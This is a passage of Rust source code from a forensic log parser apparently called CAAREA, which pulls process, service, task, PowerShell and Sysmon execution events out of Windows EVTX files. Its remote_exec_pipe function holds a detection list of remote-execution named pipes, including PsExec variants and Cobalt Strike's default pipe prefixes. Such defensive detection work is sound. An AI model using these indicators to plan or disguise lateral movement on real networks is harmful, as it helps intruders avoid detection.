use evtx::{EvtxParser, ParserSettings};
use rayon::prelude::*;
use serde_json::Value;
use std::collections::{HashMap, HashSet};
use std::error::Error;
use std::path::Path;
use chrono::Local;
use indicatif::{ProgressBar, ProgressStyle};

use crate::utils::{normalize_iso, resolve_sid};

/// Event log channels that carry execution artifacts. Matching is case-insensitive.
/// A file passed explicitly with `-f` is always parsed, whatever its name.
pub const TARGET_EVTX_FILES: [&str; 7] = [
    "Security.evtx",
    "System.evtx",
    "Windows PowerShell.evtx",
    "Microsoft-Windows-PowerShell%4Operational.evtx",
    "Microsoft-Windows-Sysmon%4Operational.evtx",
    "Microsoft-Windows-TaskScheduler%4Operational.evtx",
    "Microsoft-Windows-WMI-Activity%4Operational.evtx",
];

/// Structure for an extracted event
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Event {
    pub timestamp: String,
    pub computer: String,
    pub artifact: String,
    pub event_id: u64,
    pub pid: u32,
    pub subject_username: String,
    pub target_username: String,
    pub processname: String,
    pub commandline: Option<String>,
    pub parentprocessname: String,
    /// The file the row was read from, relative to the evidence it came in (`export/logs/Security.evtx`,
    /// `partition_0_vss_0/Windows/System32/config/SYSTEM`), the container of a carved row, the file
    /// name for a file given with `-f`. Stamped by the parser families, per file.
    pub source_file: String,
    /// Process metadata that the CSV columns do not carry (parent PID, GUIDs,
    /// integrity, hashes). Filled by the process-creation parsers, read by the hunt.
    pub meta: Option<Box<ProcMeta>>,
}

/// Extra fields of a process creation or exit record, kept in memory for the process tree
/// and the hunt rules. Never exported to the timeline CSV.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct ProcMeta {
    /// PID of the creator (4688 `ProcessId`, Sysmon `ParentProcessId`, audit/pacct `ppid`).
    pub ppid: u32,
    /// Sysmon `ProcessGuid`, stable across PID reuse.
    pub guid: String,
    /// Sysmon `ParentProcessGuid`.
    pub parent_guid: String,
    /// Sysmon `ParentCommandLine`.
    pub parent_cmdline: String,
    /// Sysmon `IntegrityLevel` or the 4688 `MandatoryLabel` translated (Low, Medium, High, System).
    pub integrity: String,
    /// 4688 `TokenElevationType`: Default, Full or Limited.
    pub token_elevation: String,
    /// Logon session (4688 `TargetLogonId` when the process was started as someone else,
    /// `SubjectLogonId` otherwise; Sysmon `LogonId`; auditd `ses`).
    pub logon_id: String,
    /// Sysmon `Hashes` as logged (`SHA256=...,MD5=...`).
    pub hashes: String,
    /// Sysmon `OriginalFileName` from the version resource.
    pub original_filename: String,
}

/// Logs a message with a human-readable timestamp and CAAREA branding
fn log_message(silent: bool, message: &str) {
    if !silent {
        let timestamp = Local::now().format("%Y-%m-%d %H:%M:%S").to_string();
        println!("[CAAREA {}] {}", timestamp, message);
    }
}

/// True when the file name is one of the targeted event log channels
pub fn is_target_evtx(filename: &str) -> bool {
    TARGET_EVTX_FILES.iter().any(|t| t.eq_ignore_ascii_case(filename))
}

/// Processes an EVTX target (file or directory) and returns extracted events
pub fn process_evtx_target(target: &Path, silent: bool) -> Result<Vec<Event>, Box<dyn Error>> {
    if target.is_dir() {
        return process_evtx_listing(&crate::parsers::scope::Listing::of(target, None), silent);
    }
    let mut all_events = vec![];
    if target.is_file() {
        log_message(silent, &format!("Processing EVTX file: {}", target.display()));
        let mut evtx_events = parse_evtx(&target.to_string_lossy())?;
        crate::utils::stamp_source_file(&mut evtx_events, &crate::utils::source_file_name(target, target));
        evtx_events.sort_by(|a, b| a.timestamp.cmp(&b.timestamp));
        print_evtx_statistics(target, &evtx_events, silent);
        all_events.extend(evtx_events);
    }
    Ok(all_events)
}

/// The event logs of a folder already walked: by the `.evtx` name, or by their first bytes
/// when the name says nothing (`Security.evtx.bak`, `Security_evtx`).
pub fn evtx_files_in(listing: &crate::parsers::scope::Listing) -> Vec<String> {
    listing
        .files
        .iter()
        .filter(|f| has_evtx_extension(f) || listing.sniffed(f) == Some(crate::utils::Sniffed::Evtx))
        .map(|f| f.to_string_lossy().to_string())
        .collect()
}

fn has_evtx_extension(path: &Path) -> bool {
    path.extension().is_some_and(|e| e.eq_ignore_ascii_case("evtx"))
}

/// [`process_evtx_target`] on a folder already walked.
pub fn process_evtx_listing(listing: &crate::parsers::scope::Listing, silent: bool) -> Result<Vec<Event>, Box<dyn Error>> {
    let target = listing.root.as_path();
    let mut all_events = vec![];
    {
        log_message(silent, &format!("Scanning directory: {}", target.display()));

        // Every .evtx is parsed: triage tools and sample corpora rename channel files, and the
        // provider/event-id classifier keeps the output clean. Well-known channels go first.
        let mut evtx_files = evtx_files_in(listing);
        evtx_files.sort_by_key(|f| {
            let known = Path::new(f)
                .file_name()
                .map(|n| is_target_evtx(&n.to_string_lossy()))
                .unwrap_or(false);
            (!known, f.to_lowercase())
        });
        let targeted = evtx_files
            .iter()
            .filter(|f| Path::new(f).file_name().map(|n| is_target_evtx(&n.to_string_lossy())).unwrap_or(false))
            .count();
        log_message(
            silent,
            &format!("Found {} EVTX files ({} well-known execution channels)", evtx_files.len(), targeted),
        );

        if evtx_files.is_empty() {
            return Ok(all_events);
        }

        let pb = ProgressBar::new(evtx_files.len() as u64);
        pb.set_style(
            ProgressStyle::default_bar()
                .template("[{elapsed_precise}] {bar:40.cyan/blue} {pos}/{len} {msg}")
                .unwrap(),
        );

        // One file per thread, in waves the memory budget allows (`threads::waves`): each wave
        // is collected in file order and the waves follow each other, so the rows come out in
        // the same order whatever the budget or the thread count.
        let sizes = crate::threads::sizes_of(&evtx_files);
        let waves = crate::threads::waves(&sizes, crate::threads::EVTX_COST_PER_BYTE, crate::threads::file_budget(), crate::threads::workers());
        if waves.len() > 1 {
            log_message(silent, &format!("Memory budget: {} EVTX files parsed in {} waves", evtx_files.len(), waves.len()));
        }
        for wave in waves {
            // on what the machine has idle as the wave starts (`threads::on_idle_cores`)
            let files = &evtx_files[wave];
            let processed_events: Vec<Vec<Event>> = crate::threads::on_idle_cores(|| files
                .par_iter()
                .filter_map(|file| {
                    let file_path = Path::new(file);
                    log_message(silent, &format!("Processing EVTX file: {}", file_path.display()));
                    let result = match parse_evtx(file) {
                        Ok(mut evtx_events) => {
                            crate::utils::stamp_source_file(&mut evtx_events, &crate::utils::source_file_name(target, file_path));
                            evtx_events.sort_by(|a, b| a.timestamp.cmp(&b.timestamp));
                            print_evtx_statistics(file_path, &evtx_events, silent);
                            Some(evtx_events)
                        }
                        Err(e) => {
                            log_message(silent, &format!("⚠️ Warning: cannot parse {}: {}", file_path.display(), e));
                            None
                        }
                    };
                    pb.inc(1);
                    result
                })
                .collect());
            all_events.extend(processed_events.into_iter().flatten());
        }

        pb.finish_and_clear();
    }

    Ok(all_events)
}

/// Prints statistics for a processed EVTX file
fn print_evtx_statistics(file_path: &Path, events: &[Event], silent: bool) {
    if events.is_empty() {
        log_message(silent, &format!("No relevant events found in: {}", file_path.display()));
        return;
    }

    let first_event = &events.first().unwrap().timestamp;
    let last_event = &events.last().unwrap().timestamp;
    let total_events = events.len();

    let unique_users: HashSet<_> = events.iter().map(|e| e.subject_username.clone()).collect();
    let unique_artifacts: HashSet<_> = events.iter().map(|e| e.artifact.clone()).collect();

    let commandline_count = events
        .iter()
        .filter(|e| e.commandline.as_ref().map(|s| !s.trim().is_empty()).unwrap_or(false))
        .count();

    log_message(
        silent,
        &format!(
            "\nSTATS EVTX Analysis: {}\n\
        ├─ First Event: {}\n\
        ├─ Last Event: {}\n\
        ├─ Total Events: {}\n\
        ├─ Unique Users: {}\n\
        ├─ Events with CommandLine: {}\n\
        ├─ Artifacts: {:?}\n\
        └─────────────────────────\n",
            file_path.display(),
            first_event,
            last_event,
            total_events,
            unique_users.len(),
            commandline_count,
            unique_artifacts
        ),
    );
}

/// Scans a directory and counts the total number of EVTX files (including subdirectories)
pub fn count_evtx_files(target: &Path) -> usize {
    find_evtx_files(target).len()
}

/// Finds the event logs of a folder, sorted, or says whether a single file is one. In a
/// folder a log is known by its `.evtx` name or by its first bytes; links to folders are
/// followed once each (`utils::walk_tree`).
pub fn find_evtx_files(target: &Path) -> Vec<String> {
    if target.is_file() {
        return if has_evtx_extension(target) { vec![target.to_string_lossy().to_string()] } else { Vec::new() };
    }
    if target.is_dir() {
        return evtx_files_in(&crate::parsers::scope::Listing::of(target, None));
    }
    Vec::new()
}

/// Parses an EVTX file and extracts relevant events
pub fn parse_evtx(file_path: &str) -> Result<Vec<Event>, Box<dyn Error>> {
    // The crate decodes as many chunks at once as it is told threads, on the pool this stage
    // runs on: a thread for every four chunks, so a small log does not wake the pool for
    // nothing (`threads::for_bytes`), and the pool's size at most.
    let timing = std::env::var_os("CAAREA_TIMING").is_some();
    let t0 = std::time::Instant::now();
    let mut parser = EvtxParser::from_path(file_path)?.with_configuration(ParserSettings::default().num_threads(crate::threads::for_bytes(std::fs::metadata(file_path).map(|m| m.len()).unwrap_or(0))));
    let opened = t0.elapsed();

    // The crate parses and serialises its chunks on rayon's pool; consuming its iterator
    // from a `par_bridge` would put that work under the bridge's lock and serialise it, so
    // the iterator is drained from this thread.
    // Records come as JSON values (no text round trip); they are turned into rows in
    // batches on rayon's pool, in order, so the result is the same whatever the thread count.
    let mut events: Vec<Event> = Vec::new();
    let mut batch: Vec<Value> = Vec::with_capacity(EXTRACT_BATCH);
    let flush = |batch: &mut Vec<Value>, events: &mut Vec<Event>| {
        events.extend(batch.par_iter().filter_map(extract_event_value).collect::<Vec<Event>>());
        batch.clear();
    };
    for record in parser.records_json_value().flatten() {
        batch.push(record.data);
        if batch.len() >= EXTRACT_BATCH {
            flush(&mut batch, &mut events);
        }
    }
    flush(&mut batch, &mut events);
    if timing {
        eprintln!("[timing]   evtx file {:<60} open {:>7.3} s, records {:>7.3} s, {} rows", Path::new(file_path).file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default(), opened.as_secs_f64(), t0.elapsed().as_secs_f64() - opened.as_secs_f64(), events.len());
    }

    Ok(events)
}

/// The `Computer` of the newest records of an event log, each with the time of its record
/// (microseconds since 1970): the records of its newest chunk, then of the chunks before it
/// while fewer than `enough` were read, three chunks at most. Made to be cheap, for naming
/// the host of a tree (`scope`): the header of each chunk says which is the newest (in a log
/// that wrapped it can be anywhere) and only those chunks, 64 KB each, are parsed.
/// Nothing for a file that is no event log, or has no record.
pub fn newest_computers(path: &Path, enough: usize) -> Vec<(i64, String)> {
    use std::io::{Read, Seek, SeekFrom};
    let mut found = Vec::new();
    let Ok(mut file) = std::fs::File::open(path) else { return found };
    let settings = std::sync::Arc::new(ParserSettings::default().num_threads(1));
    for at in chunks_newest_first(&mut file).into_iter().take(3) {
        let mut data = vec![0u8; EVTX_CHUNK as usize];
        if file.seek(SeekFrom::Start(at)).is_err() || file.read_exact(&mut data).is_err() {
            continue;
        }
        let Ok(mut chunk) = evtx::EvtxChunkData::new(data, false) else { continue };
        let Ok(mut parsed) = chunk.parse(settings.clone()) else { continue };
        for record in parsed.iter().flatten() {
            let time = record.timestamp.timestamp_micros();
            if let Ok(json) = record.into_json_value() {
                if let Some(computer) = json.data["Event"]["System"]["Computer"].as_str() {
                    found.push((time, computer.to_string()));
                }
            }
        }
        if found.len() >= enough {
            break;
        }
    }
    found
}

const EVTX_FILE_HEADER: u64 = 4096;
const EVTX_CHUNK: u64 = 65536;

/// Where the chunks of an event log that hold records start, the newest first: by the number
/// of the last record each header gives. Nothing for a file that does not start as an event
/// log does.
fn chunks_newest_first<F: std::io::Read + std::io::Seek>(file: &mut F) -> Vec<u64> {
    use std::io::SeekFrom;
    // the chunk headers of the first 4 GB are looked at: more than any log of a host holds
    const MOST_CHUNKS: u64 = 1 << 16;
    let mut magic = [0u8; 8];
    if file.seek(SeekFrom::Start(0)).is_err() || file.read_exact(&mut magic).is_err() || &magic != b"ElfFile\0" {
        return Vec::new();
    }
    let size = file.seek(SeekFrom::End(0)).unwrap_or(0);
    let chunks = (size.saturating_sub(EVTX_FILE_HEADER) / EVTX_CHUNK).min(MOST_CHUNKS);
    // (number of its last record, where it starts)
    let mut filled: Vec<(u64, u64)> = Vec::new();
    let mut head = [0u8; 40];
    for i in 0..chunks {
        let at = EVTX_FILE_HEADER + i * EVTX_CHUNK;
        if file.seek(SeekFrom::Start(at)).is_err() || file.read_exact(&mut head).is_err() || &head[..8] != b"ElfChnk\0" {
            continue;
        }
        let first = u64::from_le_bytes(head[24..32].try_into().unwrap());
        let last = u64::from_le_bytes(head[32..40].try_into().unwrap());
        // a chunk never written to says its last record is before its first
        if last != u64::MAX && last >= first {
            filled.push((last, at));
        }
    }
    filled.sort_by(|a, b| b.cmp(a));
    filled.into_iter().map(|(_, at)| at).collect()
}

/// Backwards compatible name for [`extract_event`].
pub fn extract_event_4688(json_str: &str) -> Option<Event> {
    extract_event(json_str)
}

// -------------------------------------------------------------------------------------------------
// JSON helpers
// -------------------------------------------------------------------------------------------------

/// Reads an EVTX System field that may be a plain scalar or `{ "#attributes": {...}, "#text": v }`.
fn scalar_u64(v: &Value) -> Option<u64> {
    match v {
        Value::Number(n) => n.as_u64(),
        Value::String(s) => s.trim().parse::<u64>().ok(),
        Value::Object(o) => o.get("#text").and_then(scalar_u64),
        _ => None,
    }
}

/// Collects every scalar reachable under `v` (depth-first) as strings, skipping `#attributes`.
fn collect_strings(v: &Value, out: &mut Vec<String>) {
    match v {
        Value::String(s) => out.push(s.clone()),
        Value::Number(n) => out.push(n.to_string()),
        Value::Bool(b) => out.push(b.to_string()),
        Value::Array(a) => a.iter().for_each(|x| collect_strings(x, out)),
        Value::Object(o) => {
            for (k, x) in o {
                if k != "#attributes" {
                    collect_strings(x, out);
                }
            }
        }
        Value::Null => {}
    }
}

/// Flattens EventData / UserData into `name -> text`. Nested containers (UserData\EventXML,
/// UserData\Operation_*) are flattened one level so their children become top-level fields.
/// Unnamed `<Data>` elements (classic providers such as "PowerShell") end up under "Data".
fn flatten_event_data(v: &Value, out: &mut HashMap<String, String>) {
    if let Value::Object(o) = v {
        for (k, x) in o {
            if k == "#attributes" {
                continue;
            }
            match x {
                Value::Object(inner) if !inner.contains_key("#text") => flatten_event_data(x, out),
                _ => {
                    let mut parts = Vec::new();
                    collect_strings(x, &mut parts);
                    let text = parts.join("\n");
                    out.entry(k.clone()).or_insert(text);
                }
            }
        }
    }
}

/// Parses `Key=Value` lines embedded in the free text of classic PowerShell events (400/403/800).
fn kv_lines(text: &str) -> HashMap<String, String> {
    let mut map = HashMap::new();
    for line in text.lines() {
        let line = line.trim();
        if let Some((k, v)) = line.split_once('=') {
            let k = k.trim();
            if !k.is_empty() && !k.contains(' ') {
                map.entry(k.to_string()).or_insert_with(|| v.trim().to_string());
            }
        }
    }
    map
}

/// Parses a PID written either as hex (`0x1d0`, Security log) or decimal (Sysmon, TaskScheduler).
fn parse_pid(s: &str) -> u32 {
    let t = s.trim();
    if let Some(hex) = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")) {
        u32::from_str_radix(hex, 16).unwrap_or(0)
    } else {
        t.parse::<u32>().unwrap_or(0)
    }
}

fn domain_user(domain: Option<&String>, user: Option<&String>) -> String {
    let u = user.map(|s| s.as_str()).unwrap_or("");
    let d = domain.map(|s| s.as_str()).unwrap_or("");
    match (d.is_empty() || d == "-", u.is_empty() || u == "-") {
        (true, true) => String::new(),
        (true, false) => u.to_string(),
        (false, true) => d.to_string(),
        (false, false) => format!("{}\\{}", d, u),
    }
}

fn first_nonempty<'a>(f: &'a HashMap<String, String>, keys: &[&str]) -> Option<&'a String> {
    keys.iter().filter_map(|k| f.get(*k)).find(|v| !v.trim().is_empty())
}

/// Extracts `<Command>` / `<Arguments>` from a scheduled task XML definition (4698 TaskContent).
fn task_xml_command(xml: &str) -> Option<String> {
    let cmd = xml.split("<Command>").nth(1)?.split("</Command>").next()?.trim();
    let args = xml
        .split("<Arguments>")
        .nth(1)
        .and_then(|s| s.split("</Arguments>").next())
        .map(|s| s.trim())
        .unwrap_or("");
    if args.is_empty() {
        Some(xml_unescape(cmd))
    } else {
        Some(format!("{} {}", xml_unescape(cmd), xml_unescape(args)))
    }
}

/// Decodes the five predefined XML entities (task definitions embedded in events are escaped).
pub fn xml_unescape(s: &str) -> String {
    if !s.contains('&') {
        return s.to_string();
    }
    s.replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
        .replace("&amp;", "&")
}

/// The named pipes through which a command is run on this host from another: what each
/// one is, for a 5145 on `IPC$`. Anything else opened on a share is not execution.
fn remote_exec_pipe(pipe: &str) -> Option<&'static str> {
    let p = pipe.trim_start_matches('\\').to_ascii_lowercase();
    Some(match p.as_str() {
        "svcctl" => "the service control manager (a service made or started remotely: PsExec, sc, smbexec)",
        "atsvc" => "the task scheduler (a task made remotely: at, schtasks, atexec)",
        "winreg" => "the remote registry",
        "wkssvc" | "srvsvc" | "samr" | "lsarpc" | "netlogon" | "spoolss" | "browser" | "eventlog" | "epmapper" | "lsass" | "ntsvcs" | "netdfs" | "dnsserver" | "efsrpc" | "protected_storage" | "initshutdown" | "w32time" | "trkwks" | "msgsvc" | "plugplay" | "scerpc" | "wkssvc " => return None,
        _ if p.starts_with("psexesvc") => "PsExec's service",
        _ if p.starts_with("paexec") || p.starts_with("remcom") || p.starts_with("csexec") => "a PsExec clone's service",
        _ if p.starts_with("msse-") || p.starts_with("postex_") || p.starts_with("status_") || p.starts_with("msagent_") => "a pipe name Cobalt Strike uses by default",
        _ => return None,
    })
}

/// Decides whether a (provider, event id) pair is an execution artifact and names it.
pub fn classify_event(provider: &str, event_id: u64) -> Option<String> {
    let p = provider.to_ascii_lowercase();
    let unknown = p.is_empty();
    let has = |needle: &str| p.contains(needle);
    let label = match event_id {
        // Security: process start/stop, service install, scheduled task lifecycle, audit log cleared
        4688 | 4689 | 4697..=4702 if unknown || has("security-auditing") => format!("evtx:{}", event_id),
        // Security: a program that logs on with other credentials (runas, schtasks, psexec), a
        // logon process registered with LSA, a named pipe of remote execution opened over SMB
        4648 | 4611 | 5145 if has("security-auditing") => format!("evtx:{}", event_id),
        // Boot markers: the audit subsystem starting (Security) and the kernel's own start
        // (System, Kernel-General). The process tree closes every PID at a boot.
        4608 if unknown || has("security-auditing") => "evtx:4608".to_string(),
        12 if has("kernel-general") => "evtx:12".to_string(),
        1102 if unknown || has("eventlog") => "evtx:1102".to_string(),
        // System: services and log clearing
        7045 | 7034 | 7036 if unknown || has("service control manager") => format!("evtx:{}", event_id),
        // a service that did not start, one that died and what was done about it, a start type changed
        7000 | 7009 | 7031 | 7040 if has("service control manager") => format!("evtx:{}", event_id),
        // who shut the machine down, and with which program
        1074 if p == "user32" => "evtx:1074".to_string(),
        104 if has("eventlog") => "evtx:104".to_string(),
        // Application: installers and crashes
        1033 | 1034 | 11707 | 11724 if has("msiinstaller") => format!("evtx:msi:{}", event_id),
        // an installer transaction beginning (the package and the PID that asked), one that failed
        1040 | 11708 if has("msiinstaller") => format!("evtx:msi:{}", event_id),
        // a program that could not start for its side-by-side manifest: an attempt to run it
        33 if p == "sidebyside" => "evtx:sidebyside:33".to_string(),
        // SQL Server: a configuration option changed (xp_cmdshell)
        15457 if p.starts_with("mssql") => "evtx:mssql:15457".to_string(),
        // Program Compatibility Assistant and the compatibility fixes applied to a program
        17 if has("program-compatibility-assistant") => "evtx:pca:17".to_string(),
        500 if has("application-experience") => "evtx:appexp:500".to_string(),
        // the spooler: a driver added, a plug-in library it could not load
        316 | 808 if has("printservice") => format!("evtx:print:{}", event_id),
        1000 if has("application error") => "evtx:1000".to_string(),
        1001 if has("windows error reporting") => "evtx:1001".to_string(),
        // PowerShell classic, module logging and script blocks
        400 | 800 if unknown || p == "powershell" => format!("evtx:{}", event_id),
        // the engine stopping, and each provider it starts: both carry the host's command line
        403 | 600 if p == "powershell" => format!("evtx:{}", event_id),
        // PowerShell 7 logs under its own provider name, `PowerShellCore`
        4103 | 4104 if unknown || has("microsoft-windows-powershell") || p == "powershellcore" => format!("evtx:powershell:{}", event_id),
        // an error with its context, and the pipe every PowerShell process opens when it starts
        4100 | 53504 if has("microsoft-windows-powershell") || p == "powershellcore" => format!("evtx:powershell:{}", event_id),
        // Run / RunOnce commands executed by the shell
        9707 | 9708 if has("shell-core") => format!("evtx:shell:{}", event_id),
        // AppLocker: EXE/DLL (8002-8004), MSI/script (8005-8007), packaged apps (8020-8022)
        8002..=8007 | 8020..=8022 if has("applocker") => format!("evtx:applocker:{}", event_id),
        // Defender: detection, action taken, suspicious behaviour
        1015 | 1116 | 1117 if has("windows defender") => format!("evtx:defender:{}", event_id),
        // the older detection and action events, an action that failed, protection switched
        // off, a setting changed (an exclusion added)
        1006..=1008 | 1118 | 1119 | 5001 | 5007 if has("windows defender") => format!("evtx:defender:{}", event_id),
        // Sysmon: process create/terminate, driver load, image load, file create
        1 | 5 | 6 | 7 | 11 if has("sysmon") => format!("evtx:sysmon:{}", event_id),
        // Sysmon, what a running process did: changed a file's creation time (2), connected
        // (3), started a thread in another process (8), opened another process (10), wrote
        // a named stream (15), created a pipe (17), a WMI filter, consumer or binding
        // (19-21), asked DNS (22), deleted a file (23, 26), was tampered with (25), had an
        // executable blocked (27), shredded (28) or detected (29)
        2 | 3 | 8 | 10 | 15 | 17 | 19..=23 | 25..=29 if has("sysmon") => format!("evtx:sysmon:{}", event_id),
        // Task Scheduler operational log
        100 | 102 | 106 | 107 | 108 | 110 | 118 | 119 | 129 | 140 | 141 | 142 | 200 | 201 if has("taskscheduler") => {
            format!("evtx:taskscheduler:{}", event_id)
        }
        // WMI: provider loaded, query, permanent/temporary consumers
        5857..=5861 if has("wmi-activity") => format!("evtx:wmi:{}", event_id),
        // BITS: job created / completed / transfer started / stopped
        3 | 4 | 59 | 60 if has("bits-client") => format!("evtx:bits:{}", event_id),
        _ => return None,
    };
    Some(label)
}

/// Parses `Key = Value` lines where keys may contain spaces (PowerShell 4103 `ContextInfo`).
fn kv_lines_spaced(text: &str) -> HashMap<String, String> {
    let mut map = HashMap::new();
    for line in text.lines() {
        if let Some((k, v)) = line.split_once('=') {
            let k = k.trim();
            if !k.is_empty() {
                map.entry(k.to_string()).or_insert_with(|| v.trim().to_string());
            }
        }
    }
    map
}

/// `<Data>` array of a classic provider (Application Error, MsiInstaller, WER), one entry per line.
fn data_lines(f: &HashMap<String, String>) -> Vec<String> {
    f.get("Data").map(|d| d.lines().map(|s| s.to_string()).collect()).unwrap_or_default()
}

fn nth(v: &[String], i: usize) -> String {
    v.get(i).cloned().unwrap_or_default()
}

/// Extracts an execution event from an EVTX record rendered as JSON by the `evtx` crate.
pub fn extract_event(json_str: &str) -> Option<Event> {
    let parsed: Value = serde_json::from_str(json_str).ok()?;
    extract_event_value(&parsed)
}

/// Records handed to one `par_iter` at a time while a file is read.
const EXTRACT_BATCH: usize = 4096;

/// The same, from the record already parsed as a JSON value.
pub fn extract_event_value(parsed: &Value) -> Option<Event> {
    let system = &parsed["Event"]["System"];

    let event_id = scalar_u64(&system["EventID"]).unwrap_or(0);
    let provider = system["Provider"]["#attributes"]["Name"].as_str().unwrap_or("");
    let artifact = classify_event(provider, event_id)?;

    let raw_ts = system["TimeCreated"]["#attributes"]["SystemTime"].as_str().unwrap_or("");
    let timestamp = normalize_iso(raw_ts).unwrap_or_else(|| raw_ts.to_string());
    let computer = system["Computer"].as_str().unwrap_or("Unknown Computer").to_string();
    let security_user = system["Security"]["#attributes"]["UserID"].as_str().map(resolve_sid);
    let execution_pid = system["Execution"]["#attributes"]["ProcessID"]
        .as_u64()
        .map(|v| v as u32)
        .unwrap_or(0);

    let mut f: HashMap<String, String> = HashMap::new();
    let eventdata = &parsed["Event"]["EventData"];
    if !eventdata.is_null() {
        flatten_event_data(eventdata, &mut f);
    } else {
        flatten_event_data(&parsed["Event"]["UserData"], &mut f);
    }

    let mut subject_username = String::new();
    let mut target_username = String::new();
    let mut processname = String::new();
    let mut commandline: Option<String> = None;
    let mut parentprocessname = String::new();
    let mut pid: u32 = 0;
    let mut meta: Option<Box<ProcMeta>> = None;

    match artifact.as_str() {
        "evtx:4688" => {
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            target_username = domain_user(f.get("TargetDomainName"), f.get("TargetUserName"));
            processname = f.get("NewProcessName").cloned().unwrap_or_default();
            commandline = f.get("CommandLine").cloned().filter(|s| !s.is_empty());
            parentprocessname = f.get("ParentProcessName").cloned().unwrap_or_default();
            // NewProcessId is the created process; ProcessId is the *creator* (parent).
            pid = f.get("NewProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            if pid == 0 {
                pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            }
            meta = Some(Box::new(ProcMeta {
                ppid: f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0),
                integrity: f.get("MandatoryLabel").map(|s| mandatory_label(s)).unwrap_or_default(),
                token_elevation: f.get("TokenElevationType").map(|s| token_elevation(s)).unwrap_or_default(),
                // the session the new process runs in: the one it was given when it was
                // started as someone else (`TargetLogonId`, Windows 10 on), its creator's otherwise
                logon_id: f.get("TargetLogonId").filter(|id| !matches!(id.trim(), "" | "0x0" | "0")).or_else(|| f.get("SubjectLogonId")).cloned().unwrap_or_default(),
                ..Default::default()
            }));
        }
        "evtx:4697" => {
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            processname = f.get("ServiceName").cloned().unwrap_or_default();
            commandline = f.get("ServiceFileName").cloned();
            target_username = f.get("ServiceAccount").cloned().unwrap_or_default();
            parentprocessname = "services.exe".to_string();
        }
        "evtx:4698" => {
            subject_username = domain_user(f.get("SubjectDomainName"), f.get("SubjectUserName"));
            processname = f.get("TaskName").cloned().unwrap_or_default();
            commandline = f
                .get("TaskContent")
                .and_then(|xml| task_xml_command(xml))
                .or_else(|| Some(format!("Scheduled task created: {}", processname)));
            parentprocessname = "Task Scheduler".to_string();
        }
        "evtx:7045" => {
            processname = f.get("ServiceName").cloned().unwrap_or_default();
            commandline = f.get("ImagePath").cloned();
            // who installed it is the user of the record itself (`System/Security/@UserID`);
            // the account the service runs as is `AccountName`. `StartType` is how the service
            // is configured to start, not a user: it has no column in the timeline.
            subject_username = security_user.clone().unwrap_or_default();
            target_username = first_nonempty(&f, &["AccountName", "ServiceAccount"]).cloned().unwrap_or_default();
            parentprocessname = "services.exe".to_string();
        }
        "evtx:400" | "evtx:800" => {
            // Classic PowerShell events carry unnamed <Data> elements with "Key=Value" lines.
            let text = f.get("Data").cloned().unwrap_or_default();
            let kv = kv_lines(&text);
            let host_app = kv.get("HostApplication").cloned().unwrap_or_default();
            let host_ver = kv.get("HostVersion").cloned().unwrap_or_default();
            let host_name = kv.get("HostName").cloned().unwrap_or_default();
            if event_id == 800 {
                let cmd = kv.get("CommandLine").cloned().unwrap_or_default();
                processname = if host_name.is_empty() { "PowerShell Pipeline".to_string() } else { host_name };
                commandline = Some(if cmd.is_empty() { host_app.clone() } else { cmd });
            } else {
                processname = if host_ver.is_empty() { "PowerShell".to_string() } else { format!("PowerShell v{}", host_ver) };
                commandline = Some(host_app.clone());
            }
            subject_username = kv.get("UserId").cloned().or_else(|| security_user.clone()).unwrap_or_default();
            parentprocessname = if host_app.is_empty() {
                "powershell.exe".to_string()
            } else {
                host_app.split_whitespace().next().unwrap_or("powershell.exe").to_string()
            };
            pid = execution_pid;
        }
        "evtx:powershell:4104" => {
            processname = first_nonempty(&f, &["Path"])
                .cloned()
                .unwrap_or_else(|| "PowerShell ScriptBlock".to_string());
            commandline = f.get("ScriptBlockText").cloned();
            subject_username = security_user.clone().unwrap_or_default();
            parentprocessname = "powershell.exe".to_string();
            pid = execution_pid;
        }
        "evtx:sysmon:1" => {
            processname = f.get("Image").cloned().unwrap_or_default();
            commandline = f.get("CommandLine").cloned();
            parentprocessname = f.get("ParentImage").cloned().unwrap_or_default();
            subject_username = f.get("User").cloned().unwrap_or_default();
            pid = f.get("ProcessId").map(|s| parse_pid(s)).unwrap_or(0);
            meta = Some(Box::new(ProcMeta {
                ppid: f.get("ParentProcessId").map(|s| parse_pid(s)).unwrap_or(0),
                guid: f.get("ProcessGuid").cloned().unwrap_or_default(),
                parent_guid: f.get("ParentProcessGuid").cloned().unwrap_or_default(),
                parent_cmdline: f.get("ParentCommandLine").cloned().unwrap_or_default(),
                integrity: f.get("IntegrityLevel").cloned().unwrap_or_default(),
                logon_id: f.get("LogonId").cloned().unwrap_or_default(),
                hashes: f.get("Hashes").cloned().unwrap_or_default(),
                original_filename: f.get("OriginalFileName").cloned().unwrap_or_default(),
                ..Default::default()
            }));
        }
        "evtx:taskscheduler:106" => {
            processname = f.get("TaskName").cloned().unwrap_or_default();
            subject_username = f.get("UserContext").cloned().unwrap_or_default();
            commandline = Some(format!("Scheduled task registered: {}", processname));
            parentprocessname = "Task Scheduler".to_string();
        }
        "evtx:taskscheduler:129" => {
            let task = f.get("TaskName").cloned().unwrap_or_default();
            processname = f.get("Path").cloned().unwrap_or_else(|| task.clone());
            commandline = Some(format!("Task: {}", task));
            pid = f.get("ProcessID").map(|s| parse_pid(s)).unwrap_or(0);
            parentprocessname = "Task Scheduler".to_string();
        }
        "evtx:taskscheduler:200" => {
            let task = f.get("TaskName").cloned().unwrap_or_default();
            processname = f.get("ActionName").cloned().unwrap_or_else(|| task.clone());
            commandline = Some(format!("Task action started: {}", task));
            pid = f.get("EnginePID").map(|s| parse_pid(s)).unwrap_or(0);
            parentprocessname = "Task Scheduler".to_string();
        }
        "evtx:wmi:5861" => {
            processname = f.get("CONSUMER").cloned().unwrap_or_else(|| "WMI Event Consumer".to_string());
            let mut details = f.get("PossibleCause").cloned().unwrap_or_default();
            if let Some(ess) = f.get("ESS") {
                if !ess.is_empty() {
                    details = format!("{} | Filter: {}", details.trim(), ess.trim());
                }
            }
            commandline = Some(details.trim().to_string());
